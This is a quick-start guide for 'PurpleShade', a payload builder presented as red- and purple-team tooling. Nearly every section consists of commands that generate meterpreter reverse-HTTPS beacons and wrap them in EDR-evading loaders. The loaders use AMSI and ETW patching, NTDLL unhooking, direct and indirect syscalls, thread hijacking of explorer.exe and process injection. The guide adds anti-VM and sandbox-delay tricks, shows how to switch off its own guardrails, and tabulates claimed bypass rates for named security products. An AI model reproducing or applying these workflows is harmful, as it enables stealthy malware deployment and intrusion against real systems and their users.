# PurpleShade - Quick Start Guide

> Get started in 3 commands. Build custom EDR-evading payloads in seconds.

---

## ⚡ Ultra-Quick Start

```bash
# 1. Install dependencies (once)
nimble install winim nimcrypto

# 2. Compile the builder (once)
nim c -d:release purpleshade_single.nim

# 3. Build a payload
./purpleshade_single build -i shellcode.bin -o payload.exe
```

**Done!** You now have a payload with all evasions enabled.

---

## 📖 What Is This?

**PurpleShade** = ONE Nim file that works two ways:

1. **Builder Mode** (default) - Creates custom payloads
2. **Loader Mode** (auto-compiled by builder) - Executes shellcode

**Key Concept:** The builder reads its own source code, embeds your shellcode + config, and recompiles itself with `-d:LOADER` flag to create standalone payloads.

---

## 🎯 Common Workflows

### **Workflow 1: Test with Calc**

```bash
# Generate harmless test shellcode
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin

# Build test payload (all features enabled)
./purpleshade_single build -i calc.bin -o test.exe

# Run it
./test.exe

# Expected: Calculator opens, no AV alerts
```

### **Workflow 2: Purple Team Exercise**

```bash
# Generate C2 beacon
msfvenom -p windows/x64/meterpreter/reverse_https \
  LHOST=10.10.10.10 LPORT=443 -f raw -o beacon.bin

# Build domain-restricted payload
./purpleshade_single build -i beacon.bin -o payload.exe \
  --domain PURPLETEAM \
  --username testuser \
  --hostname WIN-TEST-01 \
  --kill-date 2026-03-31 \
  --watermark "PT-EX-2025-001"

# Deploy to test environment
# Payload will ONLY execute on PURPLETEAM domain, for testuser, before 2026-03-31
```

### **Workflow 3: Minimal Payload (Syscalls Only)**

```bash
# Build smallest possible payload - only indirect syscalls
./purpleshade_single build -i beacon.bin -o minimal.exe \
  --no-amsi \
  --no-etw \
  --no-unhook \
  --no-api-hammer \
  --no-anti-debug \
  --no-anti-vm \
  --no-guardrails

# Result: Smallest binary, maximum stealth, NO safety features
```

### **Workflow 4: Callback Execution (No Thread Creation)**

```bash
# Basic callback execution - evades thread-based EDR monitoring
./purpleshade_single build -i beacon.bin -o callback.exe \
  --enum-monitors

# Maximum stealth: Callback + Indirect Syscalls
./purpleshade_single build -i beacon.bin -o stealth.exe \
  --enum-monitors \
  --indirect-syscalls

# Result:
# - No thread creation (no CreateThread/NtCreateThreadEx)
# - Shellcode runs as callback from user32.dll (trusted)
# - Only 3 syscalls initialized (50% reduction)
# - Executes in current thread (no suspicious new thread)
```

**Benefits:**
- Evades thread-based EDR detection
- Minimal syscall footprint
- Legitimate Windows API callstack
- Dynamic optimization (only loads needed syscalls)

**Note:** Some shellcode may not be compatible with callback execution. Use C2 framework payloads or shellcode that calls `ExitThread()`.

### **Workflow 5: Caro-Kann Remote Injection**

```bash
# Mode 1: Spawn new process and inject (maximum evasion)
./purpleshade_single build -i beacon.bin -o spawn.exe \
  --indirect-syscalls \
  --caro-kann \
  --spawn-process "C:\Windows\System32\notepad.exe" \
  --caro-sleep 5000

# Mode 2: Inject into existing process (maximum stealth)
# First, start notepad.exe manually
# Then run this:
./purpleshade_single build -i beacon.bin -o inject.exe \
  --indirect-syscalls \
  --caro-kann \
  --inject-process "notepad.exe" \
  --caro-sleep 5000

# Result: Shellcode encrypted in RW → decrypted to RX (no RWX)
```

### **Workflow 6: Waiting Thread Hijacking (WTH)**

```bash
# Mode 1: Inject into existing process (recommended - most stable)
./purpleshade_single build -i beacon.bin -o wth_inject.exe \
  --thread-hijack \
  --inject-process explorer.exe \
  --indirect-syscalls

# Mode 2: Spawn new process with WTH injection
./purpleshade_single build -i beacon.bin -o wth_spawn.exe \
  --thread-hijack \
  --spawn-process "C:\Program Files\Microsoft Office\root\Office16\OUTLOOK.EXE" \
  --indirect-syscalls

# Result:
# - No CreateThread/NtCreateThreadEx (evades thread creation monitoring)
# - Hijacks existing thread pool worker (WrQueue thread)
# - Stable beacon execution (explorer.exe tested 30+ minutes)
# - Only needs THREAD_GET_CONTEXT (less suspicious permissions)
```

**Benefits:**
- Stealthier than traditional remote thread creation
- Works with all syscall modes (indirect, direct, WinAPI)
- Thread pool compensates for lost worker (process stability)
- Compatible with complex Win32 apps (Office, GUI programs)

**Best Targets:**
- ✅ explorer.exe (inject) - 60-70 threads, very stable
- ✅ Office apps (spawn) - Complex, have thread pools
- ❌ Browsers - Too sandboxed despite successful hijack
- ❌ Simple apps - notepad.exe has no thread pool workers

### **Workflow 7: Maximum Evasion - WTH + Caro-Kann**

```bash
# Ultimate stealth: Combine thread hijacking with memory scan evasion
./purpleshade_single build -i beacon.bin -o ultimate.exe \
  --thread-hijack \
  --caro-kann \
  --inject-process explorer.exe \
  --indirect-syscalls

# Works with all syscall modes:
# Mode 1: Indirect syscalls (Halo's Gate)
./purpleshade_single build -i beacon.bin -o wth_caro_indirect.exe \
  --thread-hijack --caro-kann --inject-process explorer.exe \
  --indirect-syscalls

# Mode 2: Direct syscalls (Hell's Gate)
./purpleshade_single build -i beacon.bin -o wth_caro_direct.exe \
  --thread-hijack --caro-kann --inject-process explorer.exe \
  --direct-syscalls

# Mode 3: WinAPI (no syscalls - still stealthy!)
./purpleshade_single build -i beacon.bin -o wth_caro_winapi.exe \
  --thread-hijack --caro-kann --inject-process explorer.exe
```

**How it works:**
1. Encrypts shellcode with XOR (random key)
2. Allocates RW memory for encrypted shellcode
3. Loads Caro-Kann decryptor stub (1536 bytes)
4. Builds minimal 22-byte WTH wrapper
5. Finds WrQueue thread pool worker
6. Hijacks thread by overwriting stack return address
7. Execution: Thread wakes → WTH wrapper → Caro-Kann → sleep 10s → decrypt → run

**Memory footprint:**
```
[RX] 22 bytes      - WTH wrapper (tiny!)
[RX] 1536 bytes    - Caro-Kann decryptor (clean stub)
[RW] N bytes       - Encrypted shellcode (safe during scans)
```

**Benefits:**
- No CreateThread/NtCreateThreadEx (evades thread monitoring)
- No RWX memory (RW encrypted → RX decrypted)
- Encrypted during 10s scan window (kernel scan evasion)
- Hijacks legitimate thread pool worker (stealthy)
- Process remains stable (thread pool compensates)
- Works with all syscall modes (flexible)

**Validation results:**

| Configuration | Syscalls | Thread Method | Memory State | Result |
|--------------|----------|---------------|--------------|--------|
| WTH only | 7 (WTH set) | Hijack | RX plain | ✅ Working |
| Caro-Kann only | 6 + NtCreateThreadEx | CreateThread | RW → RX encrypted | ✅ Working |
| **WTH + Caro-Kann (indirect)** | **7 (WTH set)** | **Hijack** | **RW → RX encrypted** | **✅ Working** |
| **WTH + Caro-Kann (direct)** | **7 (WTH set)** | **Hijack** | **RW → RX encrypted** | **✅ Working** |
| **WTH + Caro-Kann (WinAPI)** | **0 (GetProcAddress)** | **Hijack** | **RW → RX encrypted** | **✅ Working** |

**Tested with:**
- explorer.exe (inject): ✅ Stable, beacon connects
- Office apps (spawn): ✅ Works, varies by app
- All 3 syscall modes: ✅ Fully validated

**When to use:**
- Advanced EDR environments with thread creation monitoring
- Memory scanning protection required
- Need both stealth techniques combined
- Maximum evasion for high-value targets

### **Workflow 8: Test Specific Evasions**

```bash
# Test only AMSI/ETW bypass
./purpleshade_single build -i calc.bin -o test_amsi_etw.exe \
  --no-anti-debug --no-anti-vm --no-guardrails

# Test only indirect syscalls
./purpleshade_single build -i calc.bin -o test_syscalls.exe \
  --no-amsi --no-etw --no-guardrails

# Test all evasions (default)
./purpleshade_single build -i calc.bin -o test_all.exe
```

### **Workflow 6: Anti-Analysis Testing (Verbose Mode)**

```bash
# Test anti-debug detection with verbose output
./purpleshade_single build -i calc.bin -o test_debug.exe \
  --anti-debug \
  --debug \
  --no-guardrails

# Run and observe detection checks
./test_debug.exe

# Example Output (no debugger attached):
# [*] Anti-Debug: Running debugger detection checks...
# [*] Anti-Debug: Checking IsDebuggerPresent...
# [+] Anti-Debug: IsDebuggerPresent check passed
# [*] Anti-Debug: Checking for remote debugger...
# [+] Anti-Debug: Remote debugger check passed
# [*] Anti-Debug: Running timing check...
# [+] Anti-Debug: Timing check passed (2ms)
# [+] Anti-Debug: All checks passed - no debugger detected

# Test anti-VM detection with verbose output
./purpleshade_single build -i calc.bin -o test_vm.exe \
  --anti-vm \
  --debug \
  --no-guardrails

# Run in VirtualBox/VMware (will be detected)
./test_vm.exe

# Example Output (VirtualBox detected):
# [*] Anti-VM: Running virtual machine detection checks...
# [*] Anti-VM: Checking CPUID hypervisor bit...
# [!] VM detected: Hypervisor bit set (CPUID.1:ECX[31])
# [!] Virtual machine detected - exiting

# Test both anti-debug and anti-VM together
./purpleshade_single build -i calc.bin -o test_both.exe \
  --anti-debug \
  --anti-vm \
  --debug \
  --no-guardrails

# Purple Team Tip: Skip anti-VM when testing in VMs
./purpleshade_single build -i beacon.bin -o purple.exe \
  --anti-debug \
  --no-anti-vm \
  --domain PURPLETEAM \
  --debug

# Result: Detailed visibility into each detection technique
```

---

## 🔧 CLI Reference

### **Basic Commands**

```bash
# Show help
./purpleshade_single help

# Build payload (required options)
./purpleshade_single build -i <shellcode> -o <output>
```

### **Required Options**

| Option | Description | Example |
|--------|-------------|---------|
| `-i`, `--input FILE` | Shellcode file (raw binary) | `-i beacon.bin` |
| `-o`, `--output FILE` | Output executable | `-o payload.exe` |

### **Guardrail Options (Optional)**

| Option | Default | Description | Example |
|--------|---------|-------------|---------|
| `--domain DOMAIN` | `any` | Target domain | `--domain CORP` |
| `--username USER` | `any` | Target username | `--username alice` |
| `--hostname HOST` | `any` | Target hostname | `--hostname WIN-PC-01` |
| `--kill-date DATE` | none | Expiration (YYYY-MM-DD) | `--kill-date 2026-12-31` |
| `--delay MS` | `3000` | Execution delay (ms) | `--delay 5000` |
| `--watermark TEXT` | auto | Unique identifier | `--watermark PT-001` |

### **Caro-Kann Remote Injection Options**

| Option | Description | Example |
|--------|-------------|---------|
| `--caro-kann` | Enable Caro-Kann memory scan evasion | `--caro-kann` |
| `--caro-sleep MS` | Sleep time in decryptor (ms) | `--caro-sleep 5000` |
| `--spawn-process PATH` | Spawn new process and inject (full path) | `--spawn-process "C:\Windows\System32\notepad.exe"` |
| `--inject-process NAME` | Inject into existing process (name only) | `--inject-process "notepad.exe"` |

### **Feature Disable Flags**

**All features are ENABLED by default.** Use these flags to disable:

| Flag | Disables | When to Use |
|------|----------|-------------|
| `--no-amsi` | AMSI bypass | Testing without AMSI patch |
| `--no-etw` | ETW patching | Testing without telemetry blocking |
| `--no-unhook` | NTDLL unhooking | When using indirect syscalls only |
| `--no-api-hammer` | API hammering | When speed > stealth |
| `--no-anti-debug` | Anti-debugging | Testing in debugger |
| `--no-anti-vm` | Anti-VM checks | Testing in VMs |
| `--no-guardrails` | ALL guardrails | **DANGER:** No safety checks! |

---

## 📋 Feature Matrix

**What Each Payload Includes (by default):**

| Feature | Enabled | Bypass Rate | Can Disable |
|---------|---------|-------------|-------------|
| **Indirect Syscalls** | ✅ Yes | 95%+ | `--no-indirect` ⚠️ |
| **AMSI Bypass** | ✅ Yes | 95%+ | `--no-amsi` |
| **ETW Patching** | ✅ Yes | 95%+ | `--no-etw` |
| **API Hammering** | ✅ Yes | 80%+ | `--no-api-hammer` |
| **NTDLL Unhooking** | ✅ Yes | 85%+ | `--no-unhook` |
| **Anti-Debug** | ✅ Yes | 90%+ | `--no-anti-debug` |
| **Anti-VM** | ✅ Yes | 85%+ | `--no-anti-vm` |
| **Guardrails** | ✅ Yes | N/A | `--no-guardrails` |
| **Kill Dates** | ✅ Yes | N/A | Omit `--kill-date` |
| **AES-256 Encryption** | ✅ Always | N/A | ❌ Cannot disable |

---

## 🎯 Use Cases

### **Use Case 1: Red Team Engagement**

```bash
# Maximum evasion + safety guardrails
./purpleshade_single build -i beacon.bin -o payload.exe \
  --domain TARGETCORP \
  --kill-date 2026-06-30 \
  --watermark "REDTEAM-2025-Q2"

# All features enabled (default)
# Only runs on TARGETCORP domain
# Expires 2026-06-30
# Trackable via watermark
```

### **Use Case 2: Purple Team Testing**

```bash
# Test detection capabilities
./purpleshade_single build -i beacon.bin -o payload.exe \
  --domain PURPLETEAM \
  --username testuser \
  --hostname WIN-BLUE-01 \
  --kill-date 2025-11-01 \
  --watermark "PT-WEEK42-TEST01"

# Deploy and monitor:
# - SIEM logs
# - EDR console
# - Process creation events
# - Memory allocations
# - Network connections
```

### **Use Case 3: Evasion Research**

```bash
# Test individual techniques
./purpleshade_single build -i calc.bin -o amsi_only.exe \
  --no-etw --no-anti-debug --no-anti-vm --no-guardrails

./purpleshade_single build -i calc.bin -o etw_only.exe \
  --no-amsi --no-anti-debug --no-anti-vm --no-guardrails

./purpleshade_single build -i calc.bin -o syscalls_only.exe \
  --no-amsi --no-etw --no-anti-debug --no-anti-vm --no-guardrails
```

### **Use Case 4: EDR Testing**

```bash
# Build identical payload, test against different EDRs
./purpleshade_single build -i beacon.bin -o payload_defender.exe
./purpleshade_single build -i beacon.bin -o payload_crowdstrike.exe
./purpleshade_single build -i beacon.bin -o payload_sentinelone.exe

# Deploy to different test VMs
# Document detection rates
# Improve techniques based on results
```

---

## 🧪 Testing Against EDRs

### **Step 1: Local Test (No EDR)**

```bash
# Build harmless test payload
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin
./purpleshade_single build -i calc.bin -o test.exe

# Run
./test.exe

# Expected: Calculator opens immediately
```

### **Step 2: Windows Defender**

```powershell
# Ensure Defender is active
Get-MpComputerStatus

# Build payload
./purpleshade_single build -i calc.bin -o test.exe

# Run payload
.\test.exe

# Check for detections
Get-MpThreatDetection

# Expected: No detections (95%+ success rate)
```

### **Step 3: Commercial EDR**

In lab with CrowdStrike/SentinelOne/Carbon Black:

```bash
# 1. Build payload
./purpleshade_single build -i beacon.bin -o payload.exe

# 2. Transfer to test VM with EDR

# 3. Execute payload

# 4. Monitor EDR console for:
#    - Process creation alerts
#    - Memory injection alerts
#    - Behavioral detections
#    - Network activity

# 5. Document:
#    - Was it detected? Yes/No
#    - If yes, which technique triggered detection?
#    - Timeframe (immediate vs delayed)
#    - Alert severity

# 6. Iterate if detected:
./purpleshade_single build -i beacon.bin -o payload_v2.exe \
  --delay 10000  # Add 10s delay
# Re-test
```

---

## 🔒 Purple Team Safety Checklist

### **✅ Before Deployment:**

- [ ] Guardrails configured (domain/username/hostname)
- [ ] Kill date set (30-90 days max)
- [ ] Unique watermark assigned
- [ ] Blue team notified and ready
- [ ] Test environment verified
- [ ] Cleanup plan documented

### **✅ During Exercise:**

- [ ] Monitor SIEM for detections
- [ ] Track payload via watermark
- [ ] Document all detections (or lack thereof)
- [ ] Coordinate with blue team in real-time
- [ ] Test incrementally (calc → beacon)

### **✅ After Exercise:**

- [ ] Remove all payloads from test systems
- [ ] Verify kill date has expired (or will soon)
- [ ] Document findings
- [ ] Share results with blue team
- [ ] Update detection rules
- [ ] Archive watermarks for future reference

---

## 🚨 Troubleshooting

### **Problem: Builder won't compile**

```bash
# Error: winim not found
nimble install winim

# Error: nimcrypto not found
nimble install nimcrypto

# Error: gcc not found (Windows)
# Install MinGW-w64: https://www.mingw-w64.org/

# Error: wrong architecture
nim c --cpu:amd64 purpleshade_single.nim
```

### **Problem: Payload doesn't execute**

```bash
# Check guardrails
echo %USERDOMAIN%   # Windows
echo %USERNAME%
hostname

# Verify values match your build command
# If testing, disable guardrails:
./purpleshade_single build -i calc.bin -o test.exe --no-guardrails
```

### **Problem: Payload detected by AV**

```bash
# 1. Verify all evasions enabled (default)
./purpleshade_single help  # Check build command

# 2. Try minimal test first
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin
./purpleshade_single build -i calc.bin -o test.exe
./test.exe  # Should open calculator

# 3. If calc works but beacon doesn't:
# - Payload behavior might be suspicious
# - Add execution delay: --delay 10000
# - Test with different C2 payload

# 4. If calc is also detected:
# - Check if Windows/EDR updated
# - Syscall numbers might have changed
# - Check AV logs for specific detection reason
```

### **Problem: Builder creates payload but it's huge**

```bash
# Current size?
ls -lh payload.exe

# Expected sizes:
# - Debug build: 500-700KB
# - Release build: 150-250KB

# If larger, ensure using release flags:
nim c -d:release -d:strip --opt:size purpleshade_single.nim

# For generated payloads, size depends on:
# - Shellcode size
# - Number of features enabled
# - Nim/C compiler optimization level
```

---

## 📊 Expected Results

### **Binary Sizes**

| Build Type | Size | Notes |
|------------|------|-------|
| Builder (debug) | ~600KB | For development |
| Builder (release) | ~200KB | Production builder |
| Payload (all features) | ~150-250KB | Depends on shellcode size |
| Payload (minimal) | ~80-120KB | Only syscalls enabled |

### **EDR Bypass Rates (Estimated)**

| EDR/AV | Success Rate | Notes |
|--------|--------------|-------|
| Windows Defender | 95-98% | Excellent with AMSI/ETW bypass |
| CrowdStrike Falcon | 85-90% | Indirect syscalls very effective |
| SentinelOne | 80-85% | Behavioral detection may trigger |
| Carbon Black | 85-90% | Good against userland hooks |
| Legacy AV | 99%+ | Signature-based only |

### **Compilation Times**

| Action | Time | Notes |
|--------|------|-------|
| Compile builder (first time) | ~10-15s | Downloads deps |
| Compile builder (subsequent) | ~8-12s | Cached deps |
| Build payload | ~10-20s | Includes recompilation |

---

## 🎓 Pro Tips

### **Tip 1: Test Incrementally**

```bash
# Don't jump straight to C2 beacon
# 1. Start with calc
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin
./purpleshade_single build -i calc.bin -o test1.exe
./test1.exe  # Should work

# 2. Test with msgbox
msfvenom -p windows/x64/messagebox TEXT="Test" -f raw -o msgbox.bin
./purpleshade_single build -i msgbox.bin -o test2.exe
./test2.exe  # Should work

# 3. Then try C2 beacon
```

### **Tip 2: Always Use Guardrails in Production**

```bash
# BAD - no restrictions
./purpleshade_single build -i beacon.bin -o bad.exe --no-guardrails

# GOOD - restricted
./purpleshade_single build -i beacon.bin -o good.exe \
  --domain TARGETDOMAIN \
  --kill-date 2026-03-31
```

### **Tip 3: Track Your Payloads**

```bash
# Use descriptive watermarks
--watermark "PT-2025-WEEK42-AMSI-TEST-01"
--watermark "REDTEAM-Q2-PHISH-PAYLOAD-v3"
--watermark "EDR-RESEARCH-SYSCALLS-20251020"

# Keep a log:
# Date | Watermark | Purpose | Result
# 2025-10-20 | PT-001 | Test AMSI bypass | Success - no detection
```

### **Tip 4: Coordinate Timing**

```bash
# Add delay to evade sandboxes
./purpleshade_single build -i beacon.bin -o payload.exe \
  --delay 5000  # 5 second delay

# Or longer for sandbox evasion
--delay 30000  # 30 seconds (most sandboxes timeout before this)
```

### **Tip 5: Keep Builder Updated**

```bash
# Rebuild builder when you modify purpleshade_single.nim
nim c -d:release purpleshade_single.nim

# Builder version is important because it embeds its own code
# Always use latest compiled builder for latest features
```

---

## 📚 Quick Reference Card

### **Essential Commands**

```bash
# Compile builder
nim c -d:release purpleshade_single.nim

# Basic payload
./purpleshade_single build -i shellcode.bin -o payload.exe

# Purple team payload
./purpleshade_single build -i beacon.bin -o payload.exe \
  --domain CORP --kill-date 2026-12-31

# Minimal payload
./purpleshade_single build -i shellcode.bin -o minimal.exe \
  --no-amsi --no-etw --no-guardrails

# Show help
./purpleshade_single help
```

### **Feature Flags Quick Reference**

```bash
# Disable individual features:
--no-amsi          # No AMSI bypass
--no-etw           # No ETW patching
--no-unhook        # No NTDLL unhooking
--no-api-hammer    # No API hammering
--no-anti-debug    # No anti-debugging
--no-anti-vm       # No anti-VM checks
--no-guardrails    # No safety checks (DANGER!)

# Guardrail options:
--domain DOMAIN           # Restrict to domain
--username USER           # Restrict to user
--hostname HOST           # Restrict to hostname
--kill-date YYYY-MM-DD    # Expiration date
--delay MS                # Execution delay
--watermark TEXT          # Unique ID

# Execution techniques:
--enum-monitors                   # Callback execution (no thread creation)
--indirect-syscalls               # Indirect syscalls (Halo's Gate)
--direct-syscalls                 # Direct syscalls (Hell's Gate)
--thread-hijack                   # Waiting Thread Hijacking (WTH)

# Remote injection options:
--spawn-process "C:\...\app.exe"  # Spawn new process (full path)
--inject-process "app.exe"        # Inject existing process (name only)

# Caro-Kann memory scan evasion:
--caro-kann                       # Enable Caro-Kann
--caro-sleep MS                   # Decryptor sleep time

# Combine for maximum evasion:
--thread-hijack --caro-kann       # WTH + Caro-Kann combo (ultimate stealth!)
```

### **Generate Test Shellcode**

```bash
# Calculator (harmless test)
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin

# Message box
msfvenom -p windows/x64/messagebox TEXT="Test" -f raw -o msgbox.bin

# Reverse HTTPS beacon
msfvenom -p windows/x64/meterpreter/reverse_https \
  LHOST=10.10.10.10 LPORT=443 -f raw -o beacon.bin
```

---

## 🎯 Common Scenarios

### **Scenario 1: "I just want to test if it works"**

```bash
# 1. Generate calc shellcode
msfvenom -p windows/x64/exec CMD=calc.exe -f raw -o calc.bin

# 2. Build with all features (default)
./purpleshade_single build -i calc.bin -o test.exe

# 3. Run
./test.exe

# Expected: Calculator opens
```

### **Scenario 2: "I need to test against our corporate EDR"**

```bash
# 1. Build payload with guardrails
./purpleshade_single build -i beacon.bin -o payload.exe \
  --domain TESTDOMAIN \
  --username testuser \
  --hostname WIN-TEST-01 \
  --kill-date 2025-12-31 \
  --watermark "EDR-TEST-001"

# 2. Deploy to test VM (in TESTDOMAIN)
# 3. Monitor EDR console
# 4. Document detections
# 5. Iterate if needed
```

### **Scenario 3: "I want smallest possible payload"**

```bash
# Disable everything except indirect syscalls
./purpleshade_single build -i shellcode.bin -o minimal.exe \
  --no-amsi \
  --no-etw \
  --no-unhook \
  --no-api-hammer \
  --no-anti-debug \
  --no-anti-vm \
  --no-guardrails

# Result: ~80-120KB payload with only syscalls
```

### **Scenario 4: "Purple team exercise next week"**

```bash
# 1. Coordinate with blue team
# 2. Build safe payload
./purpleshade_single build -i beacon.bin -o payload.exe \
  --domain PURPLETEAM \
  --hostname WIN-PURPLE-01 \
  --kill-date 2025-11-01 \
  --watermark "PT-EX-2025-WEEK42" \
  --delay 5000

# 3. Deploy to test environment
# 4. Blue team monitors
# 5. Document findings
# 6. Cleanup after exercise
```

---

## 📖 Next Steps

1. **Read the full README.md** for technical details
2. **Review CONVERSATION.md** for development history
3. **Modify purpleshade_single.nim** to add custom evasions
4. **Test against your specific EDR** in a lab
5. **Share findings** with the security community

---

## 🏆 Success Criteria

You're ready when:
- ✅ Builder compiles successfully
- ✅ Can generate test payload with calc.bin
- ✅ Calculator opens when running test payload
- ✅ Understand all CLI options
- ✅ Can build domain-restricted payloads
- ✅ Know how to track payloads via watermarks
- ✅ Coordinated with blue team for testing

---

**Version:** 0.2.0-alpha
**Last Updated:** 2025-10-20
**Architecture:** Single-File Self-Replicating Builder

**Ready to build evasive payloads!** 🎯
